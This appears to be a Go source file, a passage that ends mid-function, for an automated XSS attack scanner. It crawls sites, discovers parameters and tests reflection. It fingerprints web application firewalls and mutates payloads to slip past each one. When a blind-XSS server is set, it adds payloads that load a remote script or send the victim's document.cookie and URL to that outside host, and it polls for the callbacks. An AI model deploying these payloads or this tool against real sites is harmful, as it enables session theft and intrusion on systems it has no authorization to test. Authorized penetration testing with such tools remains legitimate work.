// Full pipeline:
//   Phase 1 – Crawl & discover parameters (scaner.go logic)
//   Phase 2 – Reflection test each param (scaner.go logic)
//   Phase 3 – XSS payload scan on reflected params (test_fast_good.go logic)

package main

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"hash/fnv"
	"io"
	"mime/multipart"
	"net/http"
	neturl "net/url"
		"context"    
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
	"unicode"

	"github.com/PuerkitoBio/goquery"
	"github.com/playwright-community/playwright-go"
	"golang.org/x/net/publicsuffix"
)

// ─────────────────────────────────────────────
//  Global cookie jar (set once from -cookies flag)
// ─────────────────────────────────────────────

var globalCookies []*http.Cookie // populated in main() if -cookies provided

var trustedPhase3POSTRoutes = map[string]bool{}

// ─────────────────────────────────────────────
//  Added VulneraXSS-style modules:
//  1) x8 + cewl parameter discovery hooks
//  2) urldedupe-style similarity deduplication
//  3) WAF-aware payload mutation
//  4) Blind XSS callback polling
// ─────────────────────────────────────────────

var (
	globalX8Path           string
	globalCewlPath         string
	globalParamWordlist    string
	globalBXSSPollURL      string
	globalBXSSPollToken    string
	globalEnableSmartDedup bool
)

type WAFKind string

const (
	WAFNone        WAFKind = ""
	WAFCloudflare  WAFKind = "cloudflare"
	WAFAkamai      WAFKind = "akamai"
	WAFAWS         WAFKind = "aws-waf"
	WAFModSecurity WAFKind = "modsecurity"
	WAFSucuri      WAFKind = "sucuri"
	WAFGeneric     WAFKind = "generic"
)

func detectWAFKind(status int, headers http.Header, body string) WAFKind {
	lb := strings.ToLower(body)
	lh := strings.ToLower(fmt.Sprint(headers))

	switch {
	case strings.Contains(lh, "cf-ray") || strings.Contains(lh, "cloudflare") || strings.Contains(lb, "cloudflare"):
		return WAFCloudflare
	case strings.Contains(lh, "akamai") || strings.Contains(lh, "ak_bmsc") || strings.Contains(lb, "akamai"):
		return WAFAkamai
	case strings.Contains(lh, "x-amzn-requestid") || strings.Contains(lb, "aws waf") || strings.Contains(lb, "request blocked"):
		return WAFAWS
	case strings.Contains(lb, "mod_security") || strings.Contains(lb, "modsecurity") || strings.Contains(lb, "not acceptable"):
		return WAFModSecurity
	case strings.Contains(lh, "sucuri") || strings.Contains(lb, "sucuri"):
		return WAFSucuri
	case status == 403 || status == 406 || status == 429 || status == 503:
		return WAFGeneric
	default:
		return WAFNone
	}
}

func mutatePayloadForWAF(payload string, waf WAFKind, bxssServer string) []string {
	base := []string{payload}
	if bxssServer != "" {
		cb := strings.TrimPrefix(bxssServer, "https://")
		cb = strings.TrimPrefix(cb, "http://")
		base = append(base,
			`"><script src=//`+cb+`></script>`,
			`"><img src=x onerror="new Image().src='//`+cb+`/?c='+document.cookie">`,
			`"><svg/onload=fetch('//`+cb+`/?u='+encodeURIComponent(location.href))>`,
		)
	}

	var out []string
	add := func(s string) {
		if strings.TrimSpace(s) != "" {
			out = append(out, s)
		}
	}

	for _, p := range base {
		add(p)

		// Generic case-split and entity tricks
		add(strings.ReplaceAll(p, "script", "scr<script></script>ipt"))
		add(strings.ReplaceAll(p, "alert", "confirm"))
		add(strings.ReplaceAll(p, "<", "%3C"))
		add(strings.ReplaceAll(p, ">", "%3E"))
		add(strings.ReplaceAll(p, " ", "/"))
		add(htmlEntityEncodeAngles(p))

		switch waf {
		case WAFCloudflare:
			add(strings.ReplaceAll(p, "onerror", "onpointerenter"))
			add(`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`)
			add(`"><details open ontoggle=alert(1)>`)
		case WAFAkamai:
			add(strings.ReplaceAll(p, "alert(1)", `setTimeout\\x28alert,1\\x29`))
			add(`"><svg><set onbegin=alert(1) attributeName=x>`)
		case WAFAWS:
			add(strings.ReplaceAll(p, "alert", `top["al"+"ert"]`))
			add(`"><iframe srcdoc="<svg onload=alert(1)>">`)
		case WAFModSecurity:
			add(strings.ReplaceAll(p, "=", "&#x3d;"))
			add(`"><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=alert(1) src>">`)
		case WAFSucuri:
			add(strings.ReplaceAll(p, "onload", "onauxclick"))
			add(`"><marquee onstart=alert(1)>`)
		}
	}

	return dedupeStrings(out)
}

func htmlEntityEncodeAngles(s string) string {
	s = strings.ReplaceAll(s, "<", "&#x3c;")
	s = strings.ReplaceAll(s, ">", "&#x3e;")
	return s
}

func smartURLDedup(urls []string) []string {
	seen := map[string]bool{}
	out := make([]string, 0, len(urls))

	for _, raw := range urls {
		key := similarityKey(raw)
		if key == "" || seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, raw)
	}
	return out
}

func similarityKey(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil || u.Host == "" {
		return ""
	}
	pathParts := strings.Split(u.EscapedPath(), "/")
	for i, p := range pathParts {
		lp := strings.ToLower(p)
		switch {
		case digitsRe.MatchString(lp):
			pathParts[i] = ":num"
		case hexRe.MatchString(lp):
			pathParts[i] = ":hex"
		case len(lp) > 20:
			pathParts[i] = ":long"
		}
	}

	params := make([]string, 0, len(u.Query()))
	for k := range u.Query() {
		params = append(params, k)
	}
	sort.Strings(params)

	return strings.ToLower(u.Scheme) + "://" + strings.ToLower(u.Host) + strings.Join(pathParts, "/") + "?" + strings.Join(params, "&")
}

func discoverParamsWithX8(targetURL, wordlist string, timeout time.Duration) []string {
	if globalX8Path == "" {
		if p, err := exec.LookPath("x8"); err == nil {
			globalX8Path = p
		}
	}
	if globalX8Path == "" {
		return nil
	}

	args := []string{"-u", targetURL}
	if wordlist != "" {
		args = append(args, "-w", wordlist)
	}

	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()

	cmd := exec.CommandContext(ctx, globalX8Path, args...)
	out, err := cmd.CombinedOutput()
	if err != nil && len(out) == 0 {
		return nil
	}

	return extractParamNamesFromText(string(out))
}

func discoverParamsWithCewl(pageURL string, body string, timeout time.Duration) []string {
	words := map[string]bool{}

	for _, p := range extractParamNamesFromText(body) {
		words[p] = true
	}

	// Lightweight built-in cewl-like extraction from page text/source.
	re := regexp.MustCompile(`[A-Za-z_][A-Za-z0-9_\-]{2,40}`)
	for _, m := range re.FindAllString(body, -1) {
		m = strings.TrimSpace(m)
		if validParamName(m) && !isBadParamWord(m) {
			words[m] = true
		}
	}

	// Optional external cewl if installed.
	if globalCewlPath == "" {
		if p, err := exec.LookPath("cewl"); err == nil {
			globalCewlPath = p
		}
	}
	if globalCewlPath != "" {
		ctx, cancel := context.WithTimeout(context.Background(), timeout)
		defer cancel()
		cmd := exec.CommandContext(ctx, globalCewlPath, "-q", "-m", "3", pageURL)
		if out, err := cmd.Output(); err == nil {
			for _, line := range strings.Split(string(out), "\n") {
				line = strings.TrimSpace(line)
				if validParamName(line) && !isBadParamWord(line) {
					words[line] = true
				}
			}
		}
	}

	out := make([]string, 0, len(words))
	for w := range words {
		out = append(out, w)
	}
	return dedupeStrings(out)
}

func extractParamNamesFromText(s string) []string {
	found := map[string]bool{}
	patterns := []*regexp.Regexp{
		regexp.MustCompile(`[?&]([A-Za-z_][A-Za-z0-9_\-]{1,80})=`),
		regexp.MustCompile(`(?i)\bname=["']?([A-Za-z_][A-Za-z0-9_\-]{1,80})["']?`),
		regexp.MustCompile(`(?i)\b(?:get|has|set|append)\(\s*["']([A-Za-z_][A-Za-z0-9_\-]{1,80})["']`),
		regexp.MustCompile(`(?m)^\s*([A-Za-z_][A-Za-z0-9_\-]{1,80})\s*$`),
	}
	for _, re := range patterns {
		for _, m := range re.FindAllStringSubmatch(s, -1) {
			if len(m) > 1 && validParamName(m[1]) && !isBadParamWord(m[1]) {
				found[m[1]] = true
			}
		}
	}
	out := make([]string, 0, len(found))
	for p := range found {
		out = append(out, p)
	}
	return dedupeStrings(out)
}

func isBadParamWord(s string) bool {
	s = strings.ToLower(strings.TrimSpace(s))
	if len(s) < 2 || len(s) > 80 {
		return true
	}
	bad := map[string]bool{
		"html": true, "body": true, "script": true, "style": true, "class": true,
		"function": true, "return": true, "const": true, "var": true, "let": true,
		"true": true, "false": true, "null": true, "undefined": true,
	}
	return bad[s]
}

type BXSSPollFinding struct {
	URL     string `json:"url"`
	Payload string `json:"payload"`
	Time    string `json:"time"`
	Raw     string `json:"raw,omitempty"`
}

func startBXSSAutoPoller(apiURL, token string, interval time.Duration, stop <-chan struct{}, onHit func(BXSSPollFinding)) {
	if apiURL == "" || interval <= 0 {
		return
	}
	go func() {
		t := time.NewTicker(interval)
		defer t.Stop()
		seen := map[string]bool{}

		for {
			select {
			case <-stop:
				return
			case <-t.C:
				findings := pollBXSS(apiURL, token)
				for _, f := range findings {
					id := f.URL + "|" + f.Payload + "|" + f.Time
					if seen[id] {
						continue
					}
					seen[id] = true
					if onHit != nil {
						onHit(f)
					}
				}
			}
		}
	}()
}

func pollBXSS(apiURL, token string) []BXSSPollFinding {
	req, err := http.NewRequest(http.MethodGet, apiURL, nil)
	if err != nil {
		return nil
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	c := &http.Client{Timeout: 12 * time.Second}
	resp, err := c.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 2*1024*1024))

	var direct []BXSSPollFinding
	if json.Unmarshal(b, &direct) == nil && len(direct) > 0 {
		return direct
	}

	var wrapped struct {
		Findings []BXSSPollFinding `json:"findings"`
		Events   []BXSSPollFinding `json:"events"`
		Data     []BXSSPollFinding `json:"data"`
	}
	if json.Unmarshal(b, &wrapped) == nil {
		switch {
		case len(wrapped.Findings) > 0:
			return wrapped.Findings
		case len(wrapped.Events) > 0:
			return wrapped.Events
		case len(wrapped.Data) > 0:
			return wrapped.Data
		}
	}

	// Text fallback: one callback URL per line.
	var out []BXSSPollFinding
	for _, line := range strings.Split(string(b), "\n") {
		line = strings.TrimSpace(line)
		if strings.Contains(line, "http") {
			out = append(out, BXSSPollFinding{URL: line, Time: time.Now().Format(time.RFC3339), Raw: line})
		}
	}
	return out

}

// parseCookieString parses "name=val; name2=val2" into []*http.Cookie
func parseCookieString(raw string) []*http.Cookie {
	var out []*http.Cookie
	for _, part := range strings.Split(raw, ";") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		kv := strings.SplitN(part, "=", 2)
		c := &http.Cookie{Name: strings.TrimSpace(kv[0])}
		if len(kv) == 2 {
			c.Value = strings.TrimSpace(kv[1])
		}
		out = append(out, c)
	}
	return out
}

// applyCookies injects the global cookie header into a request (if cookies are set).
func applyCookies(req *http.Request) {
	if len(globalCookies) == 0 {
		return
	}
	for _, c := range globalCookies {
		req.AddCookie(c)
	}
}

// applyPlaywrightCookies converts globalCookies into Playwright BrowserContextAddCookiesOptionsCookies
// for a given target URL (extracts domain automatically).
func playwrightCookies(targetURL string) []playwright.OptionalCookie {
	if len(globalCookies) == 0 {
		return nil
	}
	u, err := neturl.Parse(targetURL)
	if err != nil {
		return nil
	}
	domain := u.Hostname()
	out := make([]playwright.OptionalCookie, 0, len(globalCookies))
	for _, c := range globalCookies {
		name := c.Name
		value := c.Value
		out = append(out, playwright.OptionalCookie{
			Name:   name,
			Value:  value,
			Domain: playwright.String(domain),
			Path:   playwright.String("/"),
		})
	}
	return out
}

// ─────────────────────────────────────────────
//  Constants & regex (from scaner.go)
// ─────────────────────────────────────────────

const (
	DefaultTimeout = 12
	DefaultDepth   = 2
	DefaultThreads = 20
	UserAgent      = "Reflection-Scanner/3.0-Go"
	BulkPrefix     = "RF"
	MaxReadBytes   = 5 * 1024 * 1024
)

var specialChars = []string{
	"!", `"`, "#", "$", "%", "&", "'", "(", ")", "*", ",", "-", ".", "/", ":",
	";", "<", "=", ">", "?", "@", "[", `\\`, "]", "^", "_", "`", "{", "|", "}", "~",
}

var commonConversions = map[string][]string{
	`"`:  {"&quot;", "&#34;", "&#x22;", "\\u0022", "%22"},
	"'":  {"&#039;", "&#39;", "&#x27;", "&apos;", "\\u0027", "%27"},
	"<":  {"&lt;", "&#60;", "&#x3c;", "&#x3C;", "\\u003c", "%3c", "%3C"},
	">":  {"&gt;", "&#62;", "&#x3e;", "&#x3E;", "\\u003e", "%3e", "%3E"},
	"&":  {"&amp;", "&#38;", "&#x26;", "\\u0026", "%26"},
	"/":  {"&#47;", "&#x2f;", "%2f", "%2F"},
	"=":  {"&#61;", "&#x3d;", "%3d", "%3D"},
	"`":  {"&#96;", "&#x60;", "%60"},
	"(":  {"&#40;", "&#x28;", "%28"},
	")":  {"&#41;", "&#x29;", "%29"},
	"\\": {"\\\\", "\\u005c", "%5c", "%5C"},
}

var eventAttributes = map[string]bool{
	"onclick": true, "onload": true, "onerror": true, "onfocus": true, "onblur": true, "onchange": true,
	"onsubmit": true, "onmouseover": true, "onmouseenter": true, "onmouseleave": true,
	"onmousedown": true, "onmouseup": true, "oninput": true, "onkeydown": true, "onkeyup": true,
}
var urlAttributes = map[string]bool{
	"href": true, "src": true, "action": true, "formaction": true, "poster": true, "data": true, "xlink:href": true,
}
var styleAttributes = map[string]bool{"style": true}
var srcdocAttributes = map[string]bool{"srcdoc": true}
var plainAttributes = map[string]bool{
	"value": true, "title": true, "alt": true, "placeholder": true, "name": true, "id": true, "class": true,
}

var (
	paramNameRe    = regexp.MustCompile(`(?:"|')([A-Za-z_][A-Za-z0-9_\-]{1,80})(?:"|')\s*[:=]`)
	urlParamRe     = regexp.MustCompile(`[?&]([A-Za-z_][A-Za-z0-9_\-]{1,80})=`)
	fetchCallRe    = regexp.MustCompile(`(?i)(?:fetch|open|axios\.(?:get|post)|\$\.ajax|\$\.get|\$\.post)\s*\(\s*["']([^"']+)["']`)
	htmlAttrNameRe = regexp.MustCompile(`(?i)\bname=["']([A-Za-z_][A-Za-z0-9_\-]{1,80})["']`)

	quotedURLRe    = regexp.MustCompile("(?i)[\"'`]([^\"'`]+(?:\\.php|\\.jsp|\\.asp|\\.aspx|\\.html?|\\.json|\\.xml|/[^\"'`\\s?#]+|https?://[^\"'`\\s]+)[^\"'`]*)[\"'`]")
	locationSetRe  = regexp.MustCompile("(?i)(?:window\\.)?location(?:\\.href)?\\s*=\\s*[\"'`]([^\"'`]+)[\"'`]")
	locationCallRe = regexp.MustCompile("(?i)(?:window\\.)?location\\.(?:assign|replace)\\(\\s*[\"'`]([^\"'`]+)[\"'`]\\s*\\)")
	fileLikeRe     = regexp.MustCompile("(?i)[\"'`]([^\"'`]+\\.(?:php|jsp|asp|aspx|html?|json|xml))[\"'`]")

	tagMatchRe    = regexp.MustCompile(`(?is)<([a-zA-Z0-9:_-]+)\b[^>]*$`)
	attrMatchRe   = regexp.MustCompile(`(?is)([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*(?:"[^"]*$|'[^']*$|[^'"\s>]*$)`)
	htmlCommentRe = regexp.MustCompile(`(?is)<!--[^>]*$`)
	scriptBlockRe = regexp.MustCompile(`(?is)<script\b[^>]*>[^<]*$`)
	jsDoubleRe    = regexp.MustCompile(`(?s)"[^"\n]*$`)
	jsSingleRe    = regexp.MustCompile(`(?s)'[^'\n]*$`)
	htmlAttrDqRe  = regexp.MustCompile(`(?is)<[^>]+\s[\w:-]+\s*=\s*"[^"]*$`)
	htmlAttrSqRe  = regexp.MustCompile(`(?is)<[^>]+\s[\w:-]+\s*=\s*'[^']*$`)
	htmlAttrUqRe  = regexp.MustCompile(`(?is)<[^>]+\s[\w:-]+\s*=\s*[^'"\s>]*$`)
	urlContextRe  = regexp.MustCompile(`(?is)<[^>]+\s(?:href|src|action|formaction)\s*=\s*["']?[^"'>]*$`)
	digitsRe      = regexp.MustCompile(`^\d+$`)
	hexRe         = regexp.MustCompile(`^[0-9a-f]{8,}$`)
	extRe         = regexp.MustCompile(`\.(php|asp|aspx|jsp|cgi|html?|json|xml)$`)
	slugRe        = regexp.MustCompile(`[-_ ]`)
	validParamRe  = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_\-]{0,80}$`)

	jsQueryKeyRe         = regexp.MustCompile(`(?:\?|&)([A-Za-z_][A-Za-z0-9_\-]{0,80})=`)
	urlSearchParamsObjRe = regexp.MustCompile(`(?is)URLSearchParams\s*\(\s*\{([^}]*)\}`)
	searchParamsSetRe    = regexp.MustCompile(`(?i)\b(?:searchParams|params)\.set\(\s*["']([A-Za-z_][A-Za-z0-9_\-]{0,80})["']`)
	appendParamRe        = regexp.MustCompile(`(?i)\bappend\(\s*["']([A-Za-z_][A-Za-z0-9_\-]{0,80})["']`)
	readParamRe          = regexp.MustCompile(`(?i)\b(?:get|has)\(\s*["']([A-Za-z_][A-Za-z0-9_\-]{0,80})["']`)
)

// ─────────────────────────────────────────────
//  Shared types
// ─────────────────────────────────────────────

// --- Scanner (Phase 1+2) types ---

type ContextHit struct {
	Context string `json:"context"`
	Source  string `json:"source"`
	Snippet string `json:"snippet"`
}

type TestTarget struct {
	Method      string
	URL         string
	Params      []string
	ContentType string
}

type PageResult struct {
	URL             string        `json:"url"`
	BaseTestURL     string        `json:"base_test_url"`
	RequestMethod   string        `json:"request_method,omitempty"`
	Reflected       bool          `json:"reflected"`
	ReflectedParams []string      `json:"reflected_params,omitempty"`
	Results         []ParamResult `json:"results,omitempty"`
}

type SinkCandidate struct {
	Tag           string `json:"tag,omitempty"`
	Attribute     string `json:"attribute,omitempty"`
	AttributeType string `json:"attribute_type,omitempty"`
	QuoteType     string `json:"quote_type,omitempty"`
	Source        string `json:"source,omitempty"`
	Snippet       string `json:"snippet,omitempty"`
}

type ReflectionPathInfo struct {
	RawReflection       bool     `json:"raw_reflection"`
	DOMReflection       bool     `json:"dom_reflection"`
	NormalizedByBrowser bool     `json:"normalized_by_browser"`
	ServerSideEncoding  []string `json:"server_side_encoding,omitempty"`
	ClientSideDecoding  []string `json:"client_side_decoding,omitempty"`
	HTMLToDOMChanged    bool     `json:"html_to_dom_changed"`
}

type CharStatus struct {
	Char        string `json:"char"`
	RawStatus   string `json:"raw_status"`
	DOMStatus   string `json:"dom_status"`
	FinalStatus string `json:"final_status"`
}

type ParamResult struct {
	Param                  string             `json:"param"`
	Reflected              bool               `json:"reflected"`
	Contexts               []string           `json:"contexts,omitempty"`
	ContextHits            []ContextHit       `json:"context_hits,omitempty"`
	PrimaryContext         string             `json:"primary_context,omitempty"`
	Tag                    string             `json:"tag,omitempty"`
	Attribute              string             `json:"attribute,omitempty"`
	AttributeType          string             `json:"attribute_type,omitempty"`
	QuoteType              string             `json:"quote_type,omitempty"`
	SinkCandidates         []SinkCandidate    `json:"sink_candidates,omitempty"`
	ReflectionPath         ReflectionPathInfo `json:"reflection_path"`
	CharStatuses           []CharStatus       `json:"char_statuses,omitempty"`
	Allowed                []string           `json:"allowed,omitempty"`
	Blocked                []string           `json:"blocked,omitempty"`
	Converted              []string           `json:"converted,omitempty"`
	Count                  map[string]int     `json:"count,omitempty"`
	SourceSnippet          string             `json:"source_snippet,omitempty"`
	DOMSnippet             string             `json:"dom_snippet,omitempty"`
	FinalDOMSnippet        string             `json:"final_dom_snippet,omitempty"`
	BlockedByCSP           bool               `json:"blocked_by_csp"`
	LikelyXSS              bool               `json:"likely_xss"`
	LikelyFalsePositive    bool               `json:"likely_false_positive"`
	ManualReviewNeeded     bool               `json:"manual_review_needed"`
	NextTestRecommendation string             `json:"next_test_recommendation,omitempty"`
}

type PostRequestShape struct {
	Method      string
	URL         string
	Fields      []string
	Source      string
	SourcePage  string
	ContentType string
	FormBacked  bool
}

type StoredFinding struct {
	SourceURL   string   `json:"source_url"`
	SubmitURL   string   `json:"submit_url"`
	SinkURL     string   `json:"sink_url"`
	Param       string   `json:"param"`
	Marker      string   `json:"marker"`
	Method      string   `json:"method"`
	SourcePages []string `json:"source_pages,omitempty"`
	Snippet     string   `json:"snippet,omitempty"`
	Kind        string   `json:"kind"`
}

type ScannerSummary struct {
	URLsFound           int `json:"urls_found"`
	BaseTestURLsTested  int `json:"base_test_urls_tested"`
	ParametersTested    int `json:"parameters_tested"`
	ReflectedPages      int `json:"reflected_pages"`
	ReflectedParameters int `json:"reflected_parameters"`
}

// --- XSS Scanner (Phase 3) types ---

type requestSpec struct {
	Method      string
	URL         string
	ViewURL     string
	Body        string
	ContentType string
	Stored      bool
}

// Entry is a reflected-param record fed into Phase 3.
type Entry struct {
	URL             string       `json:"url"`
	BaseTestURL     string       `json:"base_test_url"`
	SinkURL         string       `json:"sink_url,omitempty"`
	RequestMethod   string       `json:"request_method,omitempty"`
	Stored          bool         `json:"stored,omitempty"`
	Reflected       bool         `json:"reflected"`
	ReflectedParams []string     `json:"reflected_params"`
	Results         []ParamCheck `json:"results"`
}

type ParamCheck struct {
	Param          string   `json:"param"`
	Reflected      bool     `json:"reflected"`
	Contexts       []string `json:"contexts"`
	PrimaryContext string   `json:"primary_context"`
	Tag            *string  `json:"tag"`
	Attribute      *string  `json:"attribute"`
	QuoteType      *string  `json:"quote_type"`
	Allowed        []string `json:"allowed"`
	Blocked        []string `json:"blocked"`
	Converted      []string `json:"converted"`
}

type ConfirmedParam struct {
	Param         string  `json:"param"`
	DialogMessage string  `json:"dialog_message"`
	ProofURL      string  `json:"proof_url"`
	Confidence    string  `json:"confidence"`
	Score         int     `json:"score"`
	Context       string  `json:"context"`
	PayloadReason string  `json:"payload_reason"`
	Payload       *string `json:"payload,omitempty"`
	Phase         string  `json:"phase,omitempty"`
}

type XSSScanResult struct {
	URL             string           `json:"url"`
	BaseTestURL     string           `json:"base_test_url"`
	Error           *string          `json:"error,omitempty"`
	TestedPayloads  int              `json:"tested_payloads"`
	BatchHit        bool             `json:"batch_hit"`
	WorkingPayload  *string          `json:"working_payload,omitempty"`
	BatchURL        *string          `json:"batch_url,omitempty"`
	ConfirmedParams []ConfirmedParam `json:"confirmed_params"`
	Phase           string           `json:"phase,omitempty"`
}

type XSSSummary struct {
	Entries         int `json:"entries"`
	TestedPayloads  int `json:"tested_payloads"`
	BatchHits       int `json:"batch_hits"`
	ConfirmedParams int `json:"confirmed_params"`
}

type XSSReport struct {
	PayloadFile string          `json:"payload_file"`
	Entries     []XSSScanResult `json:"entries"`
	Summary     XSSSummary      `json:"summary"`
}

type BrowserCheckResult struct {
	Hit           bool
	DialogMessage *string
}

type reflectedParam struct {
	Param      string
	Context    string
	Tag        string
	Attribute  string
	QuoteType  string
	Allowed    map[rune]struct{}
	Blocked    map[rune]struct{}
	Converted  map[rune]struct{}
	Confidence string
	Score      int
}

type payloadCandidate struct {
	Payload string
	Score   int
	Reason  string
}

type BrowserWorker struct {
	page       playwright.Page
	mu         sync.Mutex
	current    *BrowserCheckResult
	currentReq *requestSpec
}

type DynBrowserWorker struct {
	ctx                playwright.BrowserContext
	page               playwright.Page
	mu                 sync.Mutex
	scanner            *Scanner
	currentSourceURL   string
	currentGETParams   map[string]map[string]bool
	currentGETParamsMu *sync.Mutex
}

type DynBrowserPool struct {
	browser playwright.Browser
	workers chan *DynBrowserWorker
	all     []*DynBrowserWorker
}

// ─────────────────────────────────────────────
//  Scanner struct (Phase 1 + 2)
// ─────────────────────────────────────────────

type Scanner struct {
	startURL        string
	startRoot       string
	startHost       string
	maxDepth        int
	hostOnly        bool
	crawlWorkers    int
	testWorkers     int
	storedWorkers   int
	timeout         time.Duration
	verbose         bool
	jsonOutput      bool
	noColor         bool
	skipSpecialChar bool
	jsonOut         string
	dynamicEnabled  bool
	dynamicTimeout  time.Duration
	dynamicSettle   time.Duration

	client *http.Client

	visitedPages    map[string]bool
	visitedJS       map[string]bool
	testedPages     map[string]bool
	reported404     map[string]bool
	pageParams      map[string][]string
	postShapes      map[string]*PostRequestShape
	postSourcePages map[string]map[string]bool
	seenTargets     map[string]bool
	results         []PageResult
	storedFindings  []StoredFinding
	crawledURLs     []string

	totalURLsFound           int
	totalBaseTestURLsTested  int
	totalParametersTested    int
	totalReflectedPages      int
	totalReflectedParameters int

	muVisited sync.Mutex
	muJS      sync.Mutex
	muTested  sync.Mutex
	mu404     sync.Mutex
	muStore   sync.Mutex
	muPrint   sync.Mutex
	muSeen    sync.Mutex

	crawlQ  chan crawlItem
	testQ   chan TestTarget
	wgCrawl sync.WaitGroup
	wgTest  sync.WaitGroup
}

type crawlItem struct {
	URL   string
	Depth int
}

type Summary struct {
	URLsFound           int `json:"urls_found"`
	BaseTestURLsTested  int `json:"base_test_urls_tested"`
	ParametersTested    int `json:"parameters_tested"`
	ReflectedPages      int `json:"reflected_pages"`
	ReflectedParameters int `json:"reflected_parameters"`
}

type scanOutput struct {
	Summary        Summary         `json:"summary"`
	Results        []PageResult    `json:"results"`
	StoredFindings []StoredFinding `json:"stored_findings,omitempty"`
}

// ─────────────────────────────────────────────
//  Scanner constructors & helpers
// ─────────────────────────────────────────────

func newScanner(startURL string, depth, threads, storedWorkers, timeoutSec int, hostOnly, verbose, jsonOutput, noColor, skipSpecialChar bool, jsonOut string, dynamicEnabled bool, dynamicTimeoutMs, dynamicSettleMs int) *Scanner {
	if !strings.HasPrefix(startURL, "http://") && !strings.HasPrefix(startURL, "https://") {
		startURL = "https://" + startURL
	}
	startURL = cleanURL(startURL)

	transport := &http.Transport{
		TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
		DisableKeepAlives:     true,
		MaxIdleConns:          0,
		MaxConnsPerHost:       32,
		MaxIdleConnsPerHost:   0,
		IdleConnTimeout:       1 * time.Second,
		TLSHandshakeTimeout:   8 * time.Second,
		ResponseHeaderTimeout: time.Duration(timeoutSec) * time.Second,
		ExpectContinueTimeout: 1 * time.Second,
		ForceAttemptHTTP2:     false,
	}
	client := &http.Client{
		Timeout:   time.Duration(timeoutSec) * time.Second,
		Transport: transport,
	}
	host := hostOf(startURL)
	root := registeredDomain(host)

	return &Scanner{
		startURL:        startURL,
		startRoot:       root,
		startHost:       host,
		maxDepth:        depth,
		hostOnly:        hostOnly,
		crawlWorkers:    threads,
		testWorkers:     10,
		storedWorkers:   storedWorkers,
		timeout:         time.Duration(timeoutSec) * time.Second,
		verbose:         verbose,
		jsonOutput:      jsonOutput,
		noColor:         noColor,
		skipSpecialChar: skipSpecialChar,
		jsonOut:         jsonOut,
		dynamicEnabled:  dynamicEnabled,
		dynamicTimeout:  time.Duration(dynamicTimeoutMs) * time.Millisecond,
		dynamicSettle:   time.Duration(dynamicSettleMs) * time.Millisecond,
		client:          client,
		visitedPages:    map[string]bool{},
		visitedJS:       map[string]bool{},
		testedPages:     map[string]bool{},
		reported404:     map[string]bool{},
		pageParams:      map[string][]string{},
		postShapes:      map[string]*PostRequestShape{},
		postSourcePages: map[string]map[string]bool{},
		seenTargets:     map[string]bool{},
		results:         []PageResult{},
		storedFindings:  []StoredFinding{},
		crawledURLs:     []string{},
		crawlQ:          make(chan crawlItem, 2048),
		testQ:           make(chan TestTarget, 2048),
	}
}

func (s *Scanner) debugf(format string, args ...any) {
	if s.verbose {
		s.printf(format+"\n", args...)
	}
}

func (s *Scanner) printf(format string, args ...any) {
	s.muPrint.Lock()
	defer s.muPrint.Unlock()
	fmt.Printf(format, args...)
}

// ─────────────────────────────────────────────
//  URL / host utilities
// ─────────────────────────────────────────────

func registeredDomain(host string) string {
	host = strings.ToLower(strings.TrimSpace(host))
	if host == "" {
		return ""
	}
	etld1, err := publicsuffix.EffectiveTLDPlusOne(host)
	if err != nil {
		return host
	}
	return etld1
}

func hostOf(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil || u.Hostname() == "" {
		return ""
	}
	return strings.ToLower(u.Hostname())
}

func cleanURL(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil {
		return raw
	}
	u.Fragment = ""
	return u.String()
}

func (s *Scanner) inScope(raw string) bool {
	h := hostOf(raw)
	if h == "" {
		return false
	}
	if s.hostOnly {
		return h == s.startHost
	}
	return registeredDomain(h) == s.startRoot
}

func normalizeRoute(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil {
		return raw
	}
	u.Fragment = ""

	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	lowerPath := strings.ToLower(path)
	if lowerPath == "/index.php" || lowerPath == "/index.html" || lowerPath == "/index.htm" {
		path = "/"
	}

	return u.Scheme + "://" + strings.ToLower(u.Host) + path
}

func normalizeRouteLoose(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil {
		return strings.TrimSpace(strings.ToLower(raw))
	}
	u.Fragment = ""
	host := strings.ToLower(u.Host)
	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	path = strings.TrimRight(path, "/")
	if path == "" {
		path = "/"
	}
	if path == "/index.php" || path == "/index.html" {
		path = "/"
	}
	return strings.ToLower(u.Scheme) + "://" + host + path
}

func rebuildTrustedPhase3POSTRoutes(scanner *Scanner) {
	trustedPhase3POSTRoutes = map[string]bool{}
	if scanner == nil {
		return
	}
	for _, shape := range scanner.postShapes {
		if shape == nil || strings.ToUpper(strings.TrimSpace(shape.Method)) != http.MethodPost {
			continue
		}
		if key := normalizeRouteLoose(shape.URL); key != "" {
			trustedPhase3POSTRoutes[key] = true
		}
	}
	for _, f := range scanner.storedFindings {
		if strings.ToUpper(strings.TrimSpace(f.Method)) != http.MethodPost {
			continue
		}
		for _, raw := range []string{f.SourceURL, f.SubmitURL} {
			if key := normalizeRouteLoose(raw); key != "" {
				trustedPhase3POSTRoutes[key] = true
			}
		}
	}
}

func isTrustedPhase3POSTURL(raw string) bool {
	if len(trustedPhase3POSTRoutes) == 0 {
		return false
	}
	key := normalizeRouteLoose(raw)
	if trustedPhase3POSTRoutes[key] {
		return true
	}
	if strings.HasSuffix(key, "/index.php") {
		alt := strings.TrimSuffix(key, "/index.php")
		if alt == "" {
			alt = "/"
		}
